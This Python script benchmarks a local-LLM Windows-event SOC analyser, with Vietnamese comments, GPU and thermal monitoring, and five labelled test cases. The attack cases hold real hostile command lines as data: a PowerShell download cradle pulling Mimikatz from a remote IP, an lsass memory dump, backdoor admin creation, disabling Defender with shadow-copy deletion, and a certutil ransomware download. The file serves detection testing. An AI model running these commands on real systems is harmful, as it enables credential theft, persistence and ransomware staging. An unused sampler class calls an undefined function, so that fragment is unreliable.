"""
Đo hiệu năng trên máy local của nhóm và kiểm chứng ReAct Agent (5 kịch bản tiêu biểu, chạy thẳng Ollama local).
Đáp ứng góp ý của giảng viên: hệ thống và số đo thời gian / tài nguyên phải lấy trên máy local.
  - Mỗi ca chạy ĐÚNG đường của hệ thống: vòng 1 (analyze_batch) -> vòng 2 (analyze.second_opinion_step: ReAct khi
    vòng 1 ra ALERT / UNKNOWN) -> gộp với luật (analyze.combine_batch_results). Không dựa vào tên ca để bật ReAct.
  - GPU đo thật trong suốt lần chạy (nvidia-smi mỗi 0,5 s): VRAM cao nhất, % GPU trung bình, nhiệt độ cao nhất.
    Không đọc được thì để trống, không điền số giả. `ollama ps` cho biết mô hình chạy bao nhiêu % trên CPU / GPU.
  - Trước mỗi ca gỡ cả 2 mô hình khỏi VRAM (mọi ca nạp nguội; cột pass1_load_seconds = thời gian nạp) và chờ GPU
    nguội. Khi chạy thật, TỪNG lần gọi mô hình (vòng 1, mỗi lượt ReAct, tự thẩm định) đều chờ GPU <= BENCH_GPU_WAIT_C
    (55 °C), >= BENCH_GPU_ABORT_C (78 °C) thì dừng; thời gian chờ nguội được trừ khỏi thời gian của mô hình và ghi riêng
    ở cột pacing_wait_seconds. Lọc nhiễu như analyze_case.
  - Ghi results/local_benchmark_metrics.csv và in bảng tóm tắt tính từ chính file đó.
"""
import base64
import csv
import json
import os
import platform
import re
import statistics
import subprocess
import sys
import threading
import time
from pathlib import Path

if sys.stdout and hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

BASE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BASE / "core"))

import analyze as A  # noqa: E402
import react_agent as R  # noqa: E402
from analyze import MODELS, OLLAMA_URL, BatchVerdict, build_system_prompt, correlate_security_events  # noqa: E402

GPU_WAIT_C = int(os.getenv("BENCH_GPU_WAIT_C", "55"))
GPU_ABORT_C = int(os.getenv("BENCH_GPU_ABORT_C", "78"))  # quy tắc máy nhóm: chờ <= 55 °C, >= 78 °C thì dừng


def parse_gpu_line(line: str) -> dict:
    """'used, util, temp' của nvidia-smi (nounits). Nhiệt độ có thể là số thập phân (RTX 4050: '43.98')."""
    used, util, temp = (x.strip() for x in line.split(","))
    return {"vram_used_mib": int(float(used)), "gpu_util_pct": int(float(util)), "gpu_temp_c": float(temp)}


def read_gpu() -> dict | None:
    """Một lần đọc nvidia-smi. Không đọc được -> None (KHÔNG điền số giả)."""
    try:
        out = subprocess.run(["nvidia-smi", "--query-gpu=memory.used,utilization.gpu,temperature.gpu",
                              "--format=csv,noheader,nounits"], capture_output=True, text=True, timeout=3).stdout
        return parse_gpu_line(out.strip().splitlines()[0])
    except Exception:  # noqa: BLE001
        return None


def no_gpu_reading() -> None:
    """Không đọc được nhiệt độ GPU: mặc định DỪNG (quy tắc an toàn máy nhóm), trừ khi đặt BENCH_ALLOW_NO_GPU=1."""
    if os.getenv("BENCH_ALLOW_NO_GPU") == "1":
        print("    [!] Không đọc được nhiệt độ GPU -> chạy tiếp KHÔNG có bộ canh nhiệt (BENCH_ALLOW_NO_GPU=1)", flush=True)
        return
    raise SystemExit("[!] Không đọc được nhiệt độ GPU (nvidia-smi) -> dừng để an toàn. "
                     "Máy không có GPU NVIDIA thì đặt BENCH_ALLOW_NO_GPU=1.")


def gpu_info() -> str:
    try:
        out = subprocess.run(["nvidia-smi", "--query-gpu=name,memory.total", "--format=csv,noheader"],
                             capture_output=True, text=True, timeout=3).stdout.strip()
        return out.splitlines()[0] if out else "không đọc được nvidia-smi"
    except Exception:  # noqa: BLE001
        return "không đọc được nvidia-smi"


class GpuSampler:
    """Đọc GPU liên tục trong lúc chạy một ca (luồng nền), rồi tóm tắt bằng số đo thật."""

    def __init__(self, read=read_gpu, interval: float = 0.5):
        self.read, self.interval, self.samples = read, interval, []
        self._stop, self._thread = threading.Event(), None

    def sample_once(self) -> None:
        x = self.read()
        if x:
            self.samples.append(x)

    def _loop(self) -> None:
        while not self._stop.is_set():
            self.sample_once()
            self._stop.wait(self.interval)

    def __enter__(self):
        self.sample_once()  # mẫu nền trước khi gọi mô hình
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        return self

    def __exit__(self, *exc):
        self._stop.set()
        self._thread.join(timeout=5)

    def summary(self) -> dict:
        if not self.samples:
            return {"vram_idle_mib": "", "vram_peak_mib": "", "gpu_util_mean_pct": "", "gpu_temp_max_c": "", "samples": 0}
        # vram_*: bộ nhớ của CẢ card (gồm tiến trình khác); idle = mẫu đầu, trước khi mô hình được nạp
        return {"vram_idle_mib": self.samples[0]["vram_used_mib"],
                "vram_peak_mib": max(s["vram_used_mib"] for s in self.samples),
                "gpu_util_mean_pct": round(statistics.mean(s["gpu_util_pct"] for s in self.samples), 1),
                "gpu_temp_max_c": max(s["gpu_temp_c"] for s in self.samples), "samples": len(self.samples)}


def parse_ollama_processor(text: str, model: str) -> str:
    """Cột PROCESSOR của `ollama ps` cho đúng mô hình, vd '100% GPU' hoặc '35%/65% CPU/GPU' (một phần chạy CPU)."""
    for line in text.splitlines()[1:]:
        if line.split() and line.split()[0] == model:
            m = re.search(r"\d+%/\d+% CPU/GPU|\d+% (?:GPU|CPU)", line)
            return m.group(0) if m else ""
    return ""


def ollama_processor(model: str) -> str:
    try:
        return parse_ollama_processor(subprocess.run(["ollama", "ps"], capture_output=True, text=True,
                                                     timeout=5).stdout, model)
    except Exception:  # noqa: BLE001
        return ""


class ProcessorProbe:
    """Hỏi `ollama ps` mỗi 0,5 s trong lúc chạy tới khi thấy mô hình, để biết chạy bao nhiêu % trên CPU / GPU."""

    def __init__(self, model: str, ask=ollama_processor):
        self.model, self.ask, self.value = model, ask, ""
        self._stop, self._thread = threading.Event(), None

    def _loop(self) -> None:
        while not self._stop.is_set() and not self.value:
            self.value = self.ask(self.model)
            self._stop.wait(0.5)

    def __enter__(self):
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        return self

    def __exit__(self, *exc):
        self._stop.set()
        self._thread.join(timeout=6)


def unload_models() -> None:
    """Gỡ cả 2 mô hình khỏi VRAM trước mỗi ca: mọi ca đều nạp nguội, VRAM nền đo được là VRAM khi chưa có mô hình."""
    for m in MODELS.values():
        try:
            A.requests.post(OLLAMA_URL.replace("/api/chat", "/api/generate"), json={"model": m, "keep_alive": 0},
                            timeout=(5, 60))
        except Exception:  # noqa: BLE001 - Ollama chưa chạy thì lần gọi sau sẽ báo lỗi rõ ràng
            pass


def wait_gpu_cool() -> None:
    """Bảo vệ laptop: chờ GPU <= GPU_WAIT_C trước mỗi ca; >= GPU_ABORT_C hoặc chờ quá 10 phút vẫn nóng thì dừng hẳn.
    (Chỉ đọc được GPU; nhiệt độ CPU cần theo dõi bằng công cụ khác.)"""
    deadline = time.time() + 600
    while True:
        g = read_gpu()
        if not g:
            return no_gpu_reading()
        if g["gpu_temp_c"] >= GPU_ABORT_C:
            raise SystemExit(f"[!] GPU {g['gpu_temp_c']} °C >= {GPU_ABORT_C} °C -> dừng để bảo vệ máy")
        if g["gpu_temp_c"] <= GPU_WAIT_C:
            return
        if time.time() > deadline:
            raise SystemExit(f"[!] Chờ 10 phút GPU vẫn {g['gpu_temp_c']} °C > {GPU_WAIT_C} °C -> dừng")
        time.sleep(3)


class Pacer:
    """Canh nhiệt trước TỪNG lần gọi mô hình. Cộng dồn thời gian chờ (waited) để run_case trừ khỏi thời gian mô hình."""

    def __init__(self, read=read_gpu, sleep=time.sleep, wait_c: int = GPU_WAIT_C, abort_c: int = GPU_ABORT_C,
                 max_wait: float = 600):
        self.read, self.sleep, self.wait_c, self.abort_c, self.max_wait = read, sleep, wait_c, abort_c, max_wait
        self.waited, self.waits = 0.0, 0

    def wait(self) -> None:
        t0 = time.monotonic()
        counted = False
        while True:
            g = self.read()
            if not g:
                return no_gpu_reading()
            if g["gpu_temp_c"] >= self.abort_c:
                raise SystemExit(f"[!] GPU {g['gpu_temp_c']} °C >= {self.abort_c} °C -> dừng để bảo vệ máy")
            if g["gpu_temp_c"] <= self.wait_c:
                break
            if time.monotonic() - t0 > self.max_wait:
                raise SystemExit(f"[!] Chờ {self.max_wait:.0f} s GPU vẫn {g['gpu_temp_c']} °C -> dừng")
            if not counted:
                self.waits, counted = self.waits + 1, True
            self.sleep(3)
        self.waited += time.monotonic() - t0

    def wrap(self, fn):
        def paced(*a, **k):
            self.wait()
            return fn(*a, **k)
        return paced


PACER: Pacer | None = None  # run_local_benchmark gắn vào analyze_batch, verify_alert và react_agent._ask


class CsvAppender:
    """Ghi từng dòng ngay khi đo xong (lỗi / quá nhiệt giữa chừng không làm mất các ca đã đo). Lần ghi đầu tạo file mới."""

    def __init__(self, path: Path):
        self.path, self.fields = Path(path), None

    def add(self, row: dict) -> None:
        first = self.fields is None
        self.fields = self.fields or list(row)
        with open(self.path, "w" if first else "a", newline="", encoding="utf-8-sig" if first else "utf-8") as f:
            w = csv.DictWriter(f, fieldnames=self.fields)
            if first:
                w.writeheader()
            w.writerow(row)

import psutil


class PeakSampler:
    """Lấy mẫu nền mỗi `interval` giây trong lúc suy luận, giữ giá trị ĐỈNH của nhiệt độ GPU, % GPU, VRAM và % CPU."""

    def __init__(self, interval: float = 1.0):
        self.interval = interval
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self.gpu_temp = 0
        self.gpu_util = 0
        self.vram = 0
        self.cpu_util = 0.0

    def _sample(self):
        g = query_gpu_metrics()
        self.gpu_temp = max(self.gpu_temp, g["gpu_temp_c"])
        self.gpu_util = max(self.gpu_util, g["gpu_util_pct"])
        self.vram = max(self.vram, g["vram_used_mib"])
        self.cpu_util = max(self.cpu_util, psutil.cpu_percent(interval=None))

    def _run(self):
        psutil.cpu_percent(interval=None)  # mồi mốc đo đầu tiên
        while not self._stop.wait(self.interval):
            self._sample()

    def __enter__(self):
        self._thread.start()
        return self

    def __exit__(self, *exc):
        self._stop.set()
        self._thread.join()
        self._sample()  # một mẫu cuối để ca ngắn hơn `interval` vẫn có số đo


def build_local_test_cases() -> list[dict]:
    """Xây dựng 5 kịch bản tiêu biểu để đo hiệu năng Local và trình diễn ReAct Agent."""
    benign_b64 = base64.b64encode("Get-Service | Select-Object -First 3".encode("utf-16le")).decode("ascii")
    return [
        {
            "case_id": "local_case_1_normal_office",
            "title": "Ca 1: Tác vụ Văn phòng & Quản trị Lành tính (Normal Baseline)",
            "ground_truth": "NORMAL",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4624,
                    "time_created": "2026-11-29T08:00:01Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {"TargetUserName": "NHAN-LAM", "LogonType": "2", "IpAddress": "127.0.0.1"},
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:00:05Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\explorer.exe",
                        "NewProcessName": r"C:\Windows\System32\ipconfig.exe",
                        "CommandLine": "ipconfig /all",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_2_hard_negative_vscode_b64",
            "title": "Ca 2: Ca Biên Khó (VS Code chạy PowerShell -EncodedCommand hợp lệ & certutil -hashfile)",
            "ground_truth": "NORMAL",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:10:01Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Users\ASUS\AppData\Local\Programs\Microsoft VS Code\Code.exe",
                        "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "CommandLine": f"powershell.exe -NoProfile -EncodedCommand {benign_b64}",
                    },
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:10:03Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\certutil.exe",
                        "CommandLine": r"certutil.exe -hashfile C:\Windows\System32\notepad.exe SHA256",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_3_powershell_c2_mimikatz",
            "title": "Ca 3: Tấn công PowerShell C2 Download Cradle & Mimikatz Credential Dump (T1059.001 / T1003)",
            "ground_truth": "ALERT",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4104,
                    "time_created": "2026-11-29T08:20:01Z",
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.88:8080/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds",
                    },
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:20:02Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "NewProcessName": r"C:\Windows\System32\rundll32.exe",
                        "CommandLine": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 668 C:\Temp\lsass.dmp full",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_4_bruteforce_backdoor",
            "title": "Ca 4: Chuỗi tấn công Dò mật khẩu Brute-Force + Tạo Backdoor Admin (T1110 -> T1136 -> T1098)",
            "ground_truth": "ALERT",
            "events": [
                {
                    "event_ref": f"E000{i}",
                    "event_id": 4625,
                    "time_created": f"2026-11-29T08:30:0{i}Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {"TargetUserName": "victim_boss", "LogonType": "3", "IpAddress": "10.10.99.55"},
                }
                for i in range(1, 5)
            ]
            + [
                {
                    "event_ref": "E0005",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:30:10Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "victim_boss",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\net.exe",
                        "CommandLine": "net user soc_backdoor P@ssw0rd123! /add",
                    },
                },
                {
                    "event_ref": "E0006",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:30:12Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "victim_boss",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\net.exe",
                        "CommandLine": "net localgroup Administrators soc_backdoor /add",
                    },
                },
            ],
        },
        {
            "case_id": "local_case_5_impair_defenses_lolbas",
            "title": "Ca 5: Tắt Windows Defender + Xóa Shadow Copy + LOLBAS Certutil Download (T1562 / T1490 / T1218)",
            "ground_truth": "ALERT",
            "events": [
                {
                    "event_ref": "E0001",
                    "event_id": 4104,
                    "time_created": "2026-11-29T08:40:01Z",
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "ScriptBlockText": "Set-MpPreference -DisableRealtimeMonitoring $true; vssadmin.exe delete shadows /all /quiet",
                    },
                },
                {
                    "event_ref": "E0002",
                    "event_id": 4688,
                    "time_created": "2026-11-29T08:40:03Z",
                    "channel": "Security",
                    "computer": "NHAN-LAM-LAPTOP",
                    "data": {
                        "SubjectUserName": "NHAN-LAM",
                        "ParentProcessName": r"C:\Windows\System32\cmd.exe",
                        "NewProcessName": r"C:\Windows\System32\certutil.exe",
                        "CommandLine": r"certutil.exe -urlcache -split -f http://198.51.100.88/ransom.exe C:\Windows\Temp\r.exe",
                    },
                },
            ],
        },
    ]


def run_case(c: dict, model_key: str, sampler_factory=GpuSampler, probe_ask=None) -> dict:
    """Chạy một ca theo đúng đường của hệ thống, đo thời gian từng vòng và GPU trong suốt lần chạy."""
    model = MODELS[model_key]
    events = [{**e, "time": e.get("time") or e.get("time_created", "2026-11-29T08:00:00Z")} for e in c["events"]]
    events = [e for e in events if not A.is_benign_noise(e)] or events  # như analyze_case
    rule_findings = correlate_security_events(events)
    schema = BatchVerdict.model_json_schema()
    prompt = build_system_prompt(schema, correlation_hints="\n".join(f"- {d}" for d in rule_findings["details"]),
                                 event_ids={e["event_id"] for e in events})
    with sampler_factory() as gpu, ProcessorProbe(model, ask=probe_ask or ollama_processor) as probe:
        waited = (lambda: PACER.waited) if PACER else (lambda: 0.0)
        w0, t0 = waited(), time.perf_counter()
        verdict, meta = A.analyze_batch(events, model, prompt, schema)
        w1, t1 = waited(), time.perf_counter()
        so = A.second_opinion_step(verdict, events, model, events, rule_findings)
        w2, t2 = waited(), time.perf_counter()
    load_ns = (meta or {}).get("load_duration_ns")
    item = {"batch": 1, "event_count": len(events), "first_event_ref": events[0]["event_ref"],
            "last_event_ref": events[-1]["event_ref"], "verdict": verdict}
    _status, final = A.combine_batch_results([item], 1, [], rule_findings)
    tools = [f"{t['tool']}('{t['query']}')" for t in (so or {}).get("react_trace", []) if "tool" in t]
    return {"model_key": model_key, "model_name": model, "case_id": c["case_id"], "title": c["title"],
            "ground_truth": c["ground_truth"], "pass1_label": (so or {}).get("first_label", verdict["label"]),
            "pred_label": final["label"], "is_correct": final["label"] == c["ground_truth"],
            "pass1_seconds": round((t1 - t0) - (w1 - w0), 2),
            "pass1_load_seconds": round(load_ns / 1e9, 2) if load_ns else "",
            "react_seconds": round((t2 - t1) - (w2 - w1), 2) if so else 0.0,
            "total_seconds": round((t2 - t0) - (w2 - w0), 2), "pacing_wait_seconds": round(w2 - w0, 2), **gpu.summary(), "ollama_processor": probe.value,
            "second_opinion_method": (so or {}).get("method", ""), "react_error": (so or {}).get("error", ""),
            "react_tools": ", ".join(tools), "reason": final.get("reason", "")[:220]}


def print_summary(rows: list[dict]) -> None:
    """Bảng tóm tắt tính THẲNG từ các dòng CSV (báo cáo chép từ đây, không gõ tay)."""
    print("\nTÓM TẮT (tính từ local_benchmark_metrics.csv):")
    for mk in dict.fromkeys(r["model_key"] for r in rows):
        rs = [r for r in rows if r["model_key"] == mk]
        react = [r["react_seconds"] for r in rs if r["second_opinion_method"]]
        vram = [r["vram_peak_mib"] for r in rs if r["vram_peak_mib"] != ""]
        print(f"- {mk}: đúng {sum(r['is_correct'] for r in rs)}/{len(rs)} | vòng 1 TB "
              f"{statistics.mean(r['pass1_seconds'] for r in rs):.2f}s | vòng 2 TB "
              f"{(f'{statistics.mean(react):.2f}s trên {len(react)} ca') if react else 'không chạy'} | tổng TB "
              f"{statistics.mean(r['total_seconds'] for r in rs):.2f}s | VRAM cao nhất "
              f"{max(vram) if vram else 'không đo được'} MiB | CPU/GPU: "
              f"{', '.join(sorted({r['ollama_processor'] for r in rs if r['ollama_processor']})) or 'không đọc được'}")


def run_local_benchmark() -> list[dict]:
    print("=" * 85)
    print("   WINLOG AI SOC — ĐO HIỆU NĂNG TRÊN MÁY LOCAL & KIỂM CHỨNG REACT AGENT")
    print("=" * 85)
    print(f"- CPU      : {platform.processor() or platform.machine()}")
    print(f"- GPU      : {gpu_info()}")
    print(f"- Ollama   : {OLLAMA_URL} | ReAct: {'bật' if A.react_enabled() else 'tắt'}")
    global PACER
    PACER = Pacer()
    A.analyze_batch, A.verify_alert, R._ask = (PACER.wrap(A.analyze_batch), PACER.wrap(A.verify_alert),
                                                PACER.wrap(R._ask))
    print(f"- Canh nhiệt: trước mỗi lần gọi mô hình chờ GPU <= {GPU_WAIT_C} °C, >= {GPU_ABORT_C} °C thì dừng")
    rows = []
    out_csv = BASE / "results" / "local_benchmark_metrics.csv"
    writer = CsvAppender(out_csv)
    for model_key in ("qwen", "llama"):
        print(f"\n>>> {model_key.upper()} ({MODELS[model_key]})")
        for c in build_local_test_cases():
            unload_models()
            wait_gpu_cool()
            r = run_case(c, model_key)
            rows.append(r)
            writer.add(r)
            print(f"  • {c['case_id']}: thật={c['ground_truth']} vòng1={r['pass1_label']} -> {r['pred_label']} "
                  f"({'ĐÚNG' if r['is_correct'] else 'SAI'}) | {r['pass1_seconds']}s + {r['react_seconds']}s | "
                  f"VRAM {r['vram_peak_mib'] or '?'} MiB, {r['gpu_temp_max_c'] or '?'} °C, {r['ollama_processor'] or '?'}"
                  f"{' | ' + r['react_tools'] if r['react_tools'] else ''}")
    print(f"\n[+] Đã lưu số đo vào: {out_csv}")
    print_summary(rows)
    return rows


if __name__ == "__main__":
    run_local_benchmark()
